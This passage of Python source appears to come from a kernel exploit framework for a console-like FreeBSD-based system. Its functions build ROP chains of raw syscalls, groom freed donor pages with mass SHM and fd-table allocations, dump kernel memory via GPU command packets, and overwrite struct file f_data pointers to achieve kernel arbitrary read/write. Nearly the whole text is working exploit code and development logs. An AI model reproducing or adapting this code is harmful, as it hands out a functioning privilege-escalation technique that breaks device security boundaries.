            print(f'    pte: PTE ARW candidate correlated to chunk {changed[0][0]} '
                  f'(byte 0x{changed[0][1]:02x})')
            q['pteChunk'] = changed[0][0]
            q['pteCand'] = (c['region'], c['pg'], c['win'])
            q['pteOk'] = True
        else:
            print('    pte: no chunk mapping changed (TLB or wrong candidate)')
        return True

    # ── UMA/kernel-malloc donor-page experiment ─────────────────────
    def run_uma_experiment(self):
        """Allocate shm file objects after donor free and test whether
        their UMA slab pages reuse the stale-mapped donor pages.  If yes,
        corrupt their f_data to prove deterministic kernel read/write via
        the existing shmops ioctl 0x4004a101 (no fd-table tail marker)."""
        q = self.q; a = self.arena
        # 1. free donors
        def build_free(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.sc(r, 74, P756_P, P756_VPLEN, 0x13, out=rep + 0x00)
            self.sc(r, 74, P756_P, P756_VPLEN, 0x33, out=rep + 0x08)
            self.sc(r, 480, q['shmFd'], 0, out=rep + 0x10)
            self.sc(r, 74, P756_P2, P756_VPLEN, 0x13, out=rep + 0x18)
            self.sc(r, 74, P756_P2, P756_VPLEN, 0x33, out=rep + 0x20)
            self.sc(r, 480, q['shm2Fd'], 0, out=rep + 0x28)
            self.finish(r, stage_addr, next_addr, 0x30)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_free, b'', 0x30,
                                 timeout=15)
        if len(rep) != 0x30:
            print(f'    uma: free report missing ({len(rep)}B)')
            return False
        v = struct.unpack('<6Q', rep)
        print('    uma: free mprotect/trunc: ' + ' '.join(f'{s64(x)}' for x in v))
        if any(s64(x) != 0 for x in v):
            return False

        # 2. open 2000 SHM_ANON files (in batches) -> struct file objects
        # from the file UMA zone.  Batch reports fit the 0x800 report area.
        N_OPEN = 2000
        BATCH = 200
        fds = []
        for bi in range(N_OPEN // BATCH):
            def build_open(stage_addr, next_addr):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                for i in range(BATCH):
                    self.sc(r, 482, 1, P756_SHMT | P756_SHMBIG, 0x180,
                            out=rep + i * 8)
                self.finish(r, stage_addr, next_addr, BATCH * 8)
                return wrap(r.build(), stage_addr)
            rep = self.send_and_wait(self.cur_stage, build_open, b'',
                                     BATCH * 8, timeout=25)
            if len(rep) != BATCH * 8:
                print(f'    uma: open batch {bi} report missing ({len(rep)}B)')
                return False
            vals = [s64(x) for x in struct.unpack(f'<{BATCH}Q', rep)]
            fds.extend(vals)
        good_fds = [x for x in fds if x > 0]
        print(f'    uma: shm_open {len(good_fds)}/{N_OPEN} ok; '
              f'first={fds[0] if fds else None} last={fds[-1] if fds else None}')
        if not good_fds:
            return False

        # 4. dump donors and scan for shmops pointers
        dst = self._dump_donors('uma')
        if dst is None:
            return False
        try:
            with open('/tmp/opencode/uma_dst.bin', 'wb') as fp:
                fp.write(dst)
            print('    uma: saved /tmp/opencode/uma_dst.bin')
        except Exception as e:
            print(f'    uma: dump save failed: {e}')
        fops = (P756_SHMOPS + q['slide']) & M64
        print(f'    uma: shmops=0x{fops:x} slide=0x{q["slide"]:x}')
        matches = []
        for region, regoff in (('c2', 0), ('c1', P756_VPLEN)):
            rb = dst[regoff:regoff + P756_VPLEN]
            for pg in range(P756_PAGES):
                base = pg * P756_SZ
                page = rb[base:base + P756_SZ]
                for off in range(0, P756_SZ - 0x10, 8):
                    if u64(page, off) == fops:
                        matches.append((region, pg, off))
        print(f'    uma: shmops qword matches={len(matches)}')
        pages = {}
        for region, pg, off in matches:
            pages.setdefault((region, pg), []).append(off)
        cand_objs = []
        for (region, pg), offs in list(pages.items())[:20]:
            rb = dst[(0 if region == 'c2' else P756_VPLEN):]
            page = rb[pg * P756_SZ:(pg + 1) * P756_SZ]
            print(f'      page {region}:p{pg} shmops_offsets={offs[:8]} '
                  f'count={len(offs)}')
            for off in offs[:8]:
                obj = off - 8
                if obj < 0:
                    continue
                fd_data = u64(page, obj + 0x00)
                fd_cred = u64(page, obj + 0x10)
                f_type = struct.unpack_from('<h', page, obj + 0x20)[0]
                f_flag = u32(page, obj + 0x24)
                f_count = u32(page, obj + 0x28)
                print(f'        obj+0x{obj:x} f_data=0x{fd_data:x} '
                      f'f_cred=0x{fd_cred:x} f_type={f_type} '
                      f'f_flag=0x{f_flag:x} f_count={f_count}')
                cred_ok = (0xFFFF800000000000 <= fd_cred <= 0xFFFFFFFFFFFFFFFF)
                if cred_ok and 0 < f_count < 0x1000:
                    cand_objs.append((region, pg, obj, fd_data,
                                      fd_cred, f_flag, f_count))
        print(f'    uma: valid shm file objects in donor={len(cand_objs)}')
        if not cand_objs:
            print('    uma: no shm file objects found in donor window')
            return True
        # 5. corrupt all valid objects' f_data to MASK_ADDR-0xbc
        MASK_ADDR = (0xFFFFFFFF837C9E30 + q['slide']) & M64
        target = (MASK_ADDR - 0xBC) & M64
        by_page = {}
        for region, pg, obj, *_ in cand_objs:
            by_page.setdefault((region, pg), []).append(obj)
        for (region, pg), objs in by_page.items():
            rb = dst[(0 if region == 'c2' else P756_VPLEN):]
            page = bytearray(rb[pg * P756_SZ:(pg + 1) * P756_SZ])
            for obj in objs:
                put_u64(page, obj, target)
            if not self._gpu_write_page(region, pg, page, f'umawrite:{pg}'):
                return False
        print(f'    uma: set f_data=0x{target:x} on {len(cand_objs)} objects '
              f'(target MASK_ADDR=0x{MASK_ADDR:x})')
        # 6. ioctl batches of new fds with 0x4004a101 -> expect 0xFF
        outbase = a + F_DROUT
        found = None
        for start in range(0, len(good_fds), BATCH):
            batch = good_fds[start:start + BATCH]
            def build_rd(stage_addr, next_addr, batch=batch):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                for i, fd in enumerate(batch):
                    self.sc(r, 54, fd, 0x4004A101, outbase + i * 4,
                            out=rep + i * 8)
                self.finish(r, stage_addr, next_addr, len(batch) * 8,
                            extra=[(outbase, len(batch) * 4)])
                return wrap(r.build(), stage_addr)
            rep = self.send_and_wait(self.cur_stage, build_rd, b'',
                                     len(batch) * 8, timeout=20)
            blob = (self.recv_n(len(batch) * 4, 10)
                    if len(rep) == len(batch) * 8 else b'')
            if len(rep) != len(batch) * 8 or len(blob) != len(batch) * 4:
                print(f'    uma: read batch {start} report/blob missing '
                      f'({len(rep)}B/{len(blob)}B)')
                return False
            rets = struct.unpack(f'<{len(batch)}Q', rep)
            outs = [u32(blob, i * 4) for i in range(len(batch))]
            hits = [(batch[i], hex(outs[i]))
                    for i in range(len(batch))
                    if s64(rets[i]) == 0 and outs[i] == 0xFF]
            if hits:
                found = hits[0]
                print(f'    uma: ARW batch {start//BATCH} hit(s)={hits[:4]}')
                break
            if start == 0:
                print('    uma: first batch outs_sample='
                      f'{[hex(x) for x in outs[:16]]}')
        if found:
            q['umaArwOk'] = True
            q['umaHitFd'] = found[0]
            q['umaCred'] = cand_objs[0][4]
            print(f'    uma: ARW CONFIRMED fd={found[0]} '
                  f'(f_cred=0x{cand_objs[0][4]:x})')
        else:
            print('    uma: no fd returned 0xFF via 0x4004a101')
        return True

    # ── Escalating fd-table growth retry experiment ─────────────────
    def _find_growth_tail(self, scan, region, chunks, expected_prev=None,
                          exclude_bigs=()):
        """Find a retired fd-table tail marker (weak ok) in a donor scan."""
        b = scan['b']; SZ = P756_SZ
        for pg in range(P756_PAGES):
            page = b[pg * SZ:(pg + 1) * SZ]
            qs = struct.unpack('<2048Q', page)
            pz = sum(1 for x in qs if x == 0)
            if pz < 2040:
                continue
            for off in range(0, 0x100, 8):
                i = off // 8
                q1, q2 = qs[i], qs[i + 1]
                if not (0xFFFFFF8000000000 <= q1 < 0xFFFFFFC000000000):
                    continue
                if q1 in exclude_bigs:
                    continue
                if ((q1 + chunks * 0x4000 + 8) & 0x3FFF) != off:
                    continue
                if q2 != 0 and not (0xFFFFFF8000000000 <= q2 <
                                    0xFFFFFFC000000000 and (q2 & 0xFFF) == 8):
                    continue
                if expected_prev is not None and q2 != expected_prev:
                    continue
                q0 = qs[i - 1] if i > 0 else 0
                return {'region': region, 'pg': pg, 'off': off,
                        'val': f'{q1:x}', 'big': q1, 'zero': pz,
                        'o0': f'{q0:x}', 'tail16': f'{q2:x}',
                        'strong': True, 'chunks': chunks, 'page': page,
                        'desc': (f'{region}:p{pg}:off0x{off:x}:0x{q1:x}:'
                                 f'z{pz}:t16=0x{q2:x}:g{chunks}')}
        return None

    def _dup_to_boundary(self, target):
        q = self.q
        guard = 0
        while q.get('lastDup', -1) < target:
            guard += 1
            if guard > 40:
                print(f'    grow: too many dup stages to reach {target}')
                return False
            cur = q['lastDup']
            cnt = min(700, max(1, target - cur))
            def build_dup(stage_addr, next_addr, cnt=cnt):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                self.emit_dup_raw(r, q['zeroFd'], cnt, out_last=rep)
                self.finish(r, stage_addr, next_addr, 8)
                return wrap(r.build(), stage_addr)
            rep = self.send_and_wait(self.cur_stage, build_dup, b'', 8,
                                     timeout=25)
            if len(rep) != 8:
                print(f'    grow: dup stage report missing ({len(rep)}B)')
                return False
            last = s64(struct.unpack('<Q', rep)[0])
            if last < 0:
                print(f'    grow: dup to {target} failed last={last}')
                return False
            q['lastDup'] = last
            q['expectedDups'] = last - q['firstDup'] + 1
            if last == cur:
                print(f'    grow: dup made no progress last={last}')
                return False
        print(f'    grow: reached boundary {target} lastDup={q["lastDup"]}')
        return True

    def _get_nofile_limit(self):
        """R11aq: read RLIMIT_NOFILE (getrlimit syscall 194) and log it."""
        def build(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.sc(r, 194, 8, rep + 0x08, out=rep + 0x00)
            self.finish(r, stage_addr, next_addr, 0x18)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build, b'', 0x18, timeout=10)
        if len(rep) != 0x18:
            print(f'    limits: getrlimit report missing ({len(rep)}B)')
            return None
        v = struct.unpack('<3Q', rep)
        print(f'    limits: getrlimit(NOFILE) ret={s64(v[0])} '
              f'cur={v[1]} max={v[2]}')
        return {'ret': s64(v[0]), 'cur': v[1], 'max': v[2]}

    def _set_nofile_limit(self, cur, maxl):
        """R11aq: best-effort setrlimit(RLIMIT_NOFILE) (syscall 195)."""
        a = self.arena
        payload = struct.pack('<QQ', cur, maxl)
        def build(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.recv_into(r, a + F_LIMIT, len(payload), out=rep + 0x00)
            self.sc(r, 195, 8, a + F_LIMIT, out=rep + 0x08)
            self.sc(r, 194, 8, rep + 0x18, out=rep + 0x10)
            self.finish(r, stage_addr, next_addr, 0x30)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build, payload, 0x30,
                                 timeout=10)
        if len(rep) != 0x30:
            print(f'    limits: setrlimit report missing ({len(rep)}B)')
            return False
        v = struct.unpack('<6Q', rep)
        ok = s64(v[1]) == 0
        print(f'    limits: setrlimit({cur},{maxl}) ret={s64(v[1])} '
              f'getrlimit_now cur={v[3]} max={v[4]}')
        return ok

    def _open_live_source(self):
        """PASO5: open a NEW /dev/zero -> new struct file -> new fp.  Must be
        done AFTER growth retired the old table so retired rows keep old fps."""
        q = self.q
        path_slots = []
        def mkpath(slot):
            path_slots.append(slot)
        def build(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            _open_placeholder(r, mkpath, 0, rep + 0x00)  # O_RDONLY
            self.store_errno(r, rep + 0x08)
            self.finish(r, stage_addr, next_addr, 0x10)
            off = r.place(b'/dev/zero\x00')
            for slot in path_slots:
                r.set(slot, r.addr(off))
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build, b'', 0x10, timeout=10)
        if len(rep) != 0x10:
            print(f'    live: open new source report missing ({len(rep)}B)')
            return None
        fd = s64(struct.unpack('<Q', rep[:8])[0])
        err = u32(rep, 8)
        if fd < 0:
            print(f'    live: open new /dev/zero failed fd={fd} errno={err}')
            return None
        q['liveFd'] = fd
        print(f'    live: open new /dev/zero source newFd={fd} (errno={err})')
        return fd

    def _dup2_range(self, oldfd, lo, hi, close_new=True, chunk=1024):
        """PASO5: dup2(oldfd, fd) for fd in [lo,hi), chunked stages.
        Last chunk stores last dup2 ret and (if close_new) closes oldfd after
        the range is duplicated so fd numbering stays compact."""
        q = self.q
        fds = list(range(lo, hi))
        if not fds:
            print(f'    live: empty dup2 range [{lo},{hi})')
            return True
        total = len(fds)
        for off in range(0, total, chunk):
            part = fds[off:off + chunk]
            last = (off + chunk >= total)
            need = 0x18 if (last and close_new) else 0x8
            def build(stage_addr, next_addr, part=part, last=last, need=need):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                self.emit_dup2_raw(r, oldfd, part)
                self.store(r, rep + 0x00)
                if last and close_new:
                    self.sc(r, 6, oldfd, out=rep + 0x08)
                self.finish(r, stage_addr, next_addr, need)
                return wrap(r.build(), stage_addr)
            rep = self.send_and_wait(self.cur_stage, build, b'', need,
                                     timeout=25)
            if len(rep) != need:
                print(f'    live: dup2 chunk [{part[0]},{part[-1]}] report '
                      f'missing ({len(rep)}B/{need}B)')
                return False
            v = struct.unpack('<3Q' if need == 0x18 else '<Q', rep)
            if s64(v[0]) != part[-1]:
                print(f'    live: dup2 chunk [{part[0]},{part[-1]}] bad ret '
                      f'{s64(v[0])} (want {part[-1]})')
                return False
            if need == 0x18 and s64(v[1]) != 0:
                print(f'    live: close newFd {oldfd} failed ret={s64(v[1])}')
                return False
        if close_new:
            q['liveFd'] = -1
        return True

    def _swap_live_source(self, level):
        """PASO5: after growth to level L retired old tables (old fps only),
        open a new source and dup2 it over fds [L/2,L) in the live table."""
        lo = level // 2; hi = level
        fd = self._open_live_source()
        if fd is None:
            return False
        print(f'    live: level={level} dup2 newFd={fd} -> fds [{lo},{hi}) '
              f'({hi - lo} fds); fpNuevo live-by-construction')
        if not self._dup2_range(fd, lo, hi, close_new=True):
            return False
        self.q['liveRange'] = (lo, hi)
        print(f'    live: level={level} range [{lo},{hi}) updated; '
              f'newFd closed; retired tables keep old fps')
        return True

    def run_growth_experiment(self):
        """Free donors then escalate fd-table growth at 1024/2048/4096/8192.
        After each post-free retirement, dump donors, accept strong or weak
        tail markers and try injection/probe at the first usable one."""
        q = self.q; a = self.arena
        def build_free(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.sc(r, 74, P756_P, P756_VPLEN, 0x13, out=rep + 0x00)
            self.sc(r, 74, P756_P, P756_VPLEN, 0x33, out=rep + 0x08)
            self.sc(r, 480, q['shmFd'], 0, out=rep + 0x10)
            self.sc(r, 74, P756_P2, P756_VPLEN, 0x13, out=rep + 0x18)
            self.sc(r, 74, P756_P2, P756_VPLEN, 0x33, out=rep + 0x20)
            self.sc(r, 480, q['shm2Fd'], 0, out=rep + 0x28)
            self.finish(r, stage_addr, next_addr, 0x30)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_free, b'', 0x30,
                                 timeout=15)
        if len(rep) != 0x30:
            print(f'    grow: free report missing ({len(rep)}B)')
            return False
        v = struct.unpack('<6Q', rep)
        print('    grow: free mprotect/trunc: ' + ' '.join(f'{s64(x)}' for x in v))
        if any(s64(x) != 0 for x in v):
            return False
        # R11bo: R11bi moved limits before free and R11bj put dup700 inside
        # this free stage; on the 2048-no-tail -> 4096 path every such run
        # died at the first page verify (58b/59b 0/2), while pre-R11bi
        # survived (34/49/45b/35c/36b).  Restore the post-free stage
        # boundary: free -> limits/getrlimit stage -> dup stages.
        lim = self._get_nofile_limit()
        if lim and lim['ret'] == 0:
            need = 16384 + 16
            cur = lim['cur']; maxl = lim['max']
            if cur < need:
                if maxl == M64 or maxl >= need:
                    newmax = need if maxl == M64 else maxl
                    self._set_nofile_limit(need, newmax)
                else:
                    # R11bk: ensure_fd_limit sysctl(202,{1,27}) gives
                    # ENOENT and sysctlbyname ABI is invalid; setrlimit
                    # (16400) ret=0 but clamps to 12555 and lowers the
                    # current 13952 limit.  Do not raise/scan; just log.
                    print(f'    limits: RLIMIT_NOFILE hard max={maxl} < '
                          f'{need}; 16384 boundary unavailable (no sysctl)')
        # R11aq: grow1024 never produced a tail in any run (chunks=3 marker
        # absent); skipping its dump/scan saves ~0.7s of kill exposure.
        # Crossing 1024 still happens inside _dup_to_boundary(2048):
        # 2048 retires chunks=6, 4096 chunks=12, 8192 chunks=24.  The 16384
        # extension (chunks=48) is best-effort; failure stops cleanly.
        # ZCode 29-dic: interim 2048-only rule.  Default stops cleanly if
        # 2048 has no fresh tail; MOTO_LEVELS=2048,4096,8192 re-enables.
        import os as _os
        levels = growth_levels()
        print(f'    grow: levels={levels} '
              f'(MOTO_LEVELS={(_os.environ.get("MOTO_LEVELS") or "2048")})')
        prev_tail = None; prev_found = False; known_bigs = set()
        saved_tail = None; saved_chunks = None; prev_dst = None
        prev_fps = None
        for target, chunks in levels:
            if not self._dup_to_boundary(target):
                if target > 8192:
                    print(f'    grow{target}: extension unavailable '
                          f'(dup/fd limit); stopping growth')
                    break
                return False
            # R11bs: extend PASO5 live-by-construction to the FIRST level
            # (2048) too.  There is no previous dump, so take a pre-swap donor
            # dump to learn the old fps; then swap [L/2,L) to a new source
            # AFTER growth retired the old table.  Main dump after swap: the
            # new fp is absent from the pre-swap dump and from retired tables
            # (retired before swap) -> liveFps={fpNuevo}; old-fp targets are
            # dropped, so no stale page is ever injected (fixes 76 death vs
            # 78 stale-restore HEN-FAIL tension).
            if prev_fps is None:
                pre_dst = self._dump_donors(f'grow{target}_pre')
                if pre_dst is None:
                    return False
                pre_tg = (
                    p756_scan_targets({'b': pre_dst[:P756_VPLEN]}, 'c2',
                                      q['firstDup'], q['lastDup']) +
                    p756_scan_targets({'b': pre_dst[P756_VPLEN:]}, 'c1',
                                      q['firstDup'], q['lastDup']))
                pre_fps = {t['fp'] for t in pre_tg
                           if t.get('fp') is not None}
                if pre_fps:
                    prev_fps = pre_fps
                    print(f'    grow{target}: pre-swap old fps={len(pre_fps)} '
                          f'(R11bs live discriminator)')
                else:
                    print(f'    grow{target}: pre-swap dump found no fps; '
                          f'legacy fallback')
            # PASO5/R11bs: growth retired the old table (old fps only); now
            # open a NEW source and dup2 fds [L/2,L) in the live table.
            if prev_fps is not None:
                if not self._swap_live_source(target):
                    print(f'    grow{target}: live source swap failed')
                    return False
            # confirm growth happened (lastDup >= target)
            dst = self._dump_donors(f'grow{target}')
            if dst is None:
                return False
            # R11bn: pages that changed since the previous boundary dump are
            # freshly allocated kernel objects (likely the new live fdtable);
            # unchanged pages are retired/stale and may sit on free lists.
            # Remember fresh pages so setup_exploit verifies/injects them
            # first (moto-58b died reading stale c2:p172 before fresh p300).
            fresh_pages = set()
            if prev_dst is not None and len(prev_dst) == len(dst):
                for reg, roff in (('c2', 0), ('c1', P756_VPLEN)):
                    for pg in range(P756_PAGES):
                        off = roff + pg * P756_SZ
                        if prev_dst[off:off + P756_SZ] != dst[off:off + P756_SZ]:
                            fresh_pages.add((reg, pg))
            q['freshPages'] = fresh_pages
            prev_dst = dst
            sp = _save_dump(f'growth_{target}_{_run_tag()}.bin', dst)
            if sp:
                print(f'    grow{target}: dump saved {sp}')
            else:
                print(f'    grow{target}: dump not saved '
                      f'(MOTO_SAVEDUMP!=1 or no writable dir)')
            c2 = p756_scan(dst[:P756_VPLEN])
            c1 = p756_scan(dst[P756_VPLEN:])
            for reg, sc in (('c2', c2), ('c1', c1)):
                print(f'      grow{target} {reg}: {p756_grow_diag(sc, chunks)}')
            exp_prev = None
            if prev_found and prev_tail is not None:
                exp_prev = ((prev_tail['big'] +
                             prev_tail['chunks'] * 0x4000 + 8) & M64)
            t = self._find_growth_tail(c2, 'c2', chunks, exp_prev,
                                       known_bigs)
            fresh = t is not None
            if t is None:
                t = self._find_growth_tail(c1, 'c1', chunks, exp_prev,
                                           known_bigs)
                fresh = t is not None
            tg_c2 = p756_scan_targets(c2, 'c2', q['firstDup'], q['lastDup'])
            tg_c1 = p756_scan_targets(c1, 'c1', q['firstDup'], q['lastDup'])
            nt = len(tg_c2) + len(tg_c1)
            cur_fps = {t['fp'] for t in (tg_c2 + tg_c1)
                       if t.get('fp') is not None}
            if prev_fps is None:
                live_fps = set()
                q['liveMode'] = False
            else:
                q['liveMode'] = True
                # If the previous dump had no fp at all we cannot classify
                # old vs new safely -> skip injection rather than risk stale.
                live_fps = (cur_fps - prev_fps) if prev_fps else set()
            q['liveFps'] = live_fps
            prev_fps = (set(prev_fps) if prev_fps is not None else set()) | cur_fps
            reuse = False; tc = chunks
            if not fresh and saved_tail is not None:
                # R11aq: reuse an earlier tail's scratch page (k24 VA) when
                # this boundary only produced fresh live targets.
                curp = self._read_target_page(saved_tail['region'],
                                              saved_tail['pg'])
                p24 = bytes(self.page24) if hasattr(self, 'page24') else b''
                okp = (curp is not None and
                       (curp == saved_tail.get('page') or
                        (p24 and curp == p24)))
                if okp:
                    t = saved_tail; tc = saved_chunks; reuse = True
                    print(f'    grow{target}: no new tail; reusing scratch '
                          f'from {t["desc"]} (chunks={tc}, page intact)')
                else:
                    print(f'    grow{target}: prior scratch page changed or '
                          f'unreadable; dropping tail reuse')
                    saved_tail = None; saved_chunks = None
            tdesc = ((t['desc'] + (' [reuse]' if reuse else ''))
                     if t else None)
            print(f'    grow{target}: chunks={chunks} lastDup={q["lastDup"]} '
                  f'c2tails={len(c2["tails"])} c1tails={len(c1["tails"])} '
                  f'targets={nt} liveMode={q["liveMode"]} '
                  f'liveFps={len(live_fps)} found_tail={tdesc}')
            if t is None:
                prev_found = False
                continue
            if fresh:
                known_bigs.add(t['big'])
                prev_tail = t; prev_found = True
                saved_tail = t; saved_chunks = chunks
            self.scan_c1 = c1; self.scan_c2 = c2; self.dst = dst
            ready = self.setup_exploit(c1, c2, tc, q['expectedDups'],
                                       tail_override=t, chunks_override=tc)
            if not ready:
                print(f'    grow{target}: setup/inject prep failed; continuing growth')
                prev_found = False; prev_tail = None
                continue
            print(f'    grow{target}: forced tail ready note={q.get("note")}')
            orig_targets = list(q.get('targets', []))
            tails = q.get('tails', [])
            failed_stale = False
            for ti in range(max(1, len(tails))):
                if ti > 0:
                    tti = tails[ti]
                    tci = tti.get('chunks', tc)
                    self.apply_tail(ti, tci)
                    q['targets'] = list(orig_targets)
                    print(f'    grow{target}: tail retry {ti + 1}/'
                          f'{len(tails)} note={q.get("note")}')
                if not self.run_inject_probe():
                    print(f'    grow{target}: injection/probe failed')
                    return False
                if self.run_probe_and_read():
                    print(f'    grow{target}: ARW SUCCESS hitFd={q.get("hitFd")} '
                          f'credOk={q.get("credOk")} '
                          f'staticRetsOk={q.get("staticRetsOk")}')
                    q['growthArwOk'] = True
                    return True
                # R11am: injected pages were stale (retired tables); keep
                # growing (4096/8192).  R11ay: fcntl=-1 means invalid tail
                # k24 -> restore before next tail / growth.
                raw_p = q.get('lastProbeRaw', [])
                bad_probe = any(x == 0xFFFFFFFF for x in raw_p)
                if bad_probe or q.get('hitFd', -1) >= 0:
                    print(f'    grow{target}: probe saw invalid fds '
                          f'(0xffffffff={bad_probe}, hitFd={q.get("hitFd", -1)}) '
                          f'-> restoring injected targets before continue')
                    try:
                        self._restore_all_targets(q, f'grow{target}-fail')
                    except Exception as e:
                        print(f'    grow{target}: restore failed: {e}')
                        return False
                    q['targets'] = list(orig_targets)
                if bad_probe and ti + 1 < len(tails):
                    continue
                failed_stale = True
                break
            print(f'    grow{target}: probe/cred/static failed; '
                  f'continuing growth (targets were stale)')
            q['exploitReady'] = False
            q['growthArwOk'] = False
            q['credOk'] = False
            prev_found = False; prev_tail = None
            continue
        print('    grow: no usable tail at any growth level; '
              'vfork disabled -> stop cleanly (relaunch)')
        return True

    # ── DST scan + in-run higher fd-table tail retries ───────────────
    def scan_and_report(self, label, dst, tail_chunks):
        self.dst = dst
        sp = _save_dump('last_dst.bin', dst)
        if sp is None:
            print(f'    {label}: could not save DST (no writable dir)')
        print(f'    {label}: scanning DST c2/c1...')
        t0 = time.time()
        self.scan_c2 = p756_scan(dst[:P756_VPLEN])
        self.scan_c1 = p756_scan(dst[P756_VPLEN:2 * P756_VPLEN])
        cmap = self.q.setdefault('tailChunksByBig', {})
        for sc in (self.scan_c2, self.scan_c1):
            for t in sc['tails']:
                if t['strong'] and t['val'] not in cmap:
                    cmap[t['val']] = tail_chunks
        print(f'    {label} scan done in {time.time()-t0:.2f}s: '
              f'c1 tails={len(self.scan_c1["tails"])} cap16k={len(self.scan_c1["cap16k"])} '
              f'cap32k={len(self.scan_c1["cap32k"])} cap64k={len(self.scan_c1["cap64k"])} '
              f'c2 tails={len(self.scan_c2["tails"])} cap16k={len(self.scan_c2["cap16k"])} '
              f'cap32k={len(self.scan_c2["cap32k"])} cap64k={len(self.scan_c2["cap64k"])}')
        for reg, sc in (('c1', self.scan_c1), ('c2', self.scan_c2)):
            print(f'      {reg}: cap8k={sc["cap8k"]} cap16k={sc["cap16k"]} '
                  f'cap32k={sc["cap32k"]} near={sc["near"]} '
                  f'ptrs={sc["ptrs"][:6]}')
            for t in sc['tails'][:6]:
                print(f'      tail {reg} p{t["pg"]} val=0x{t["val"]} z{t["zero"]} '
                      f't16=0x{t["tail16"]} strong={t["strong"]}')
            zc = sc['zcounts']
            top = sorted(range(len(zc)), key=lambda i: -zc[i])[:6]
            for pg in top:
                base = pg * P756_SZ
                print(f'      {reg} topz p{pg} z={zc[pg]} '
                      f'o0=0x{u64(sc["b"], base):x} '
                      f'+8=0x{u64(sc["b"], base+8):x} '
                      f'+16=0x{u64(sc["b"], base+16):x}')
        return True

    def gpu_dump_dst(self, label, tail_chunks):
        q = self.q; a = self.arena
        def build(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            # let shared GC queue settle after the parent's R15 reads
            for _ in range(4):
                self.sc(r, 240, a + F_SLEEP50, 0)
            self.recv_into(r, P756_CMD, P756_PM4_BYTES, out=rep + 0x00)
            self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT, a + F_SUBREAD,
                    out=rep + 0x08)
            self.sc(r, 240, a + F_SLEEP50, 0, out=rep + 0x10)
            self.recv_into(r, P756_CMD, P756_PM4_BYTES, out=rep + 0x18)
            self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT, a + F_SUBREAD,
                    out=rep + 0x20)
            self.store_errno(r, rep + 0x30)
            self.sc(r, 240, a + F_SLEEP50, 0, out=rep + 0x28)
            extra = [(P756_DST + i * 0x100000, 0x100000) for i in range(18)]
            self.finish(r, stage_addr, next_addr, 0x38, extra=extra)
            return wrap(r.build(), stage_addr)
        pm4a = make_pm4_read(P756_P, P756_DST + P756_VPLEN)
        pm4b = make_pm4_read(P756_P2, P756_DST)
        rep = self.send_and_wait(self.cur_stage, build, pm4a + pm4b,
                                 0x38, timeout=20)
        if len(rep) != 0x38:
            print(f'    {label}: dump report missing ({len(rep)}B): {rep.hex()}')
            return False
        v = struct.unpack('<7Q', rep)
        print(f'    {label}: recvA={s64(v[0])} subA={s64(v[1])} slpA={s64(v[2])} '
              f'recvB={s64(v[3])} subB={s64(v[4])} slpB={s64(v[5])} '
              f'subB_errno={u32(rep,0x30)}')
        if any(s64(v[i]) != 0 for i in (1, 2, 4, 5)):
            print(f'    {label}: GPU dump syscall failure errno={u32(rep,0x30)}')
            return False
        dst = self.recv_n(P756_DST_LEN, 120)
        print(f'    {label}: DST dump received {len(dst)}/{P756_DST_LEN} bytes')
        if len(dst) != P756_DST_LEN:
            return False
        return self.scan_and_report(label, dst, tail_chunks)

    def _limit_payload(self, cur=0, maxl=0, newval=0):
        # Raw sysctl(202) MIB {CTL_KERN=1, KERN_MAXFILESPERPROC=27}; plus
        # sysctlbyname scratch strings, setrlimit struct and r9-clear helper.
        b = bytearray(0x100)
        put_u32(b, 0x00, 1)
        put_u32(b, 0x04, 27)
        put_u64(b, 0x20, 4)                  # raw oldlenp (initial 4)
        n1 = b'kern.maxfilesperproc\x00'
        b[0x40:0x40 + len(n1)] = n1
        put_u64(b, 0x70, 4)                  # byname1 oldlenp (initial 4)
        put_u32(b, 0x80, newval)
        put_u64(b, 0x90, cur)
        put_u64(b, 0x98, maxl)
        n2 = b'kern.ostype\x00'
        b[0xA0:0xA0 + len(n2)] = n2
        put_u64(b, 0xC0, 4)                  # byname2 oldlenp (initial 4)
        put_u64(b, 0xD0, 0xFFFFFFFFFFFFFFFC)  # -4 for clearing r9=4
        return bytes(b)

    def get_fd_limits(self):
        a = self.arena
        payload = self._limit_payload()
        def build(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.recv_into(r, a + F_LIMIT, len(payload), out=rep + 0x30)
            # getrlimit(RLIMIT_NOFILE=8, &rlim at rep+8)
            self.sc(r, 194, 8, rep + 0x08, out=rep + 0x00)
            # raw sysctl(202, MIB{1,27}, 2, oldp=rep+0x20,
            #             oldlenp=a+F_LIMIT+0x20, newp=0, newlen=R9=0)
            self.clear_r9(r)
            self.sc(r, 202, a + F_LIMIT, 2, rep + 0x20,
                    a + F_LIMIT + 0x20, 0, out=rep + 0x18)
            self.store_errno(r, rep + 0x28)
            # load updated oldlenp from arena to rep+0x38
            r.pop_rdi(a + F_LIMIT + 0x20)
            r.qw(self.LC + _r.LC_LOAD_RDI)
            self.store(r, rep + 0x38)
            # sysctlbyname("kern.maxfilesperproc", oldp=rep+0x48,
            #              oldlenp=a+F_LIMIT+0x70, newp=0, newlen=0)
            self.call_lk(r, 0x121A0, a + F_LIMIT + 0x40,
                         rep + 0x48, a + F_LIMIT + 0x70, 0, 0,
